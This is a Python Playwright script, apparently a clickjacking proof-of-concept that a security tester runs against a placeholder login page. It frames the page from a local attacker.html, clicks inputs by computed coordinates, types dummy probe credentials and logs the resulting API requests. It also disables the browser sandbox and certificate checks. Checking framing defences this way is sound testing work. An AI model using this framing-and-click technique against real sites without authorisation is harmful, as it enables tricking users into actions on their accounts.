from playwright.sync_api import sync_playwright
import os, urllib.parse, json
CHROME="/root/.cache/ms-playwright/chromium-1255/chrome-linux64/chrome"
u=urllib.parse.urlsplit(os.environ["HTTP_PROXY"])  # 平台记录代理
proxy={"server":f"http://{u.hostname}:{u.port}","bypass":"127.0.0.1,localhost",
       "username":urllib.parse.unquote(u.username),"password":urllib.parse.unquote(u.password)}

# attacker.html:
# <iframe id="target" src="https://TARGET/login/" width="1200" height="800"></iframe>
# 本地静态服务：python3 -m http.server 18080 --bind 127.0.0.1

with sync_playwright() as p:
    b=p.chromium.launch(executable_path=CHROME,headless=True,
        args=["--no-sandbox","--ignore-certificate-errors"],proxy=proxy)
    pg=b.new_context(ignore_https_errors=True,viewport={"width":1280,"height":900}).new_page()
    cap=[]
    pg.on("request",lambda r: cap.append(("req",r.method,r.url,r.all_headers().get("origin"))) if "api." in r.url else None)
    pg.on("response",lambda r: cap.append(("resp",r.status,r.url)) if "api." in r.url else None)
    pg.goto("http://127.0.0.1:18080/attacker.html",wait_until="load",timeout=60000)
    pg.wait_for_timeout(9000)
    fr=next(f for f in pg.frames if "TARGET" in f.url)
    print("title:",fr.title()); print("text:",fr.locator("body").inner_text()[:200])
    box=pg.eval_on_selector("#target","e=>{const r=e.getBoundingClientRect();return{x:r.x,y:r.y}}")
    rects=fr.evaluate("""()=>{const g=s=>{const e=document.querySelector(s);if(!e)return null;
        const r=e.getBoundingClientRect();return{x:r.x,y:r.y,w:r.width,h:r.height}};
        return{user:g('input[type=text]'),pass:g('input[type=password]'),btn:g('button')};}""")
    def click(r): pg.mouse.click(box["x"]+r["x"]+r["w"]/2, box["y"]+r["y"]+r["h"]/2); pg.wait_for_timeout(400)
    click(rects["user"]); pg.keyboard.type("nonexistent-probe@example.com")
    click(rects["pass"]); pg.keyboard.type("Passw0rd!probe")
    print("inject check:", fr.eval_on_selector('input[type=text]','e=>e.value'))
    click(rects["btn"]); pg.wait_for_timeout(6000)
    pg.screenshot(path="clickjack_action.png")
    print(json.dumps(cap[-6:],ensure_ascii=False)); b.close()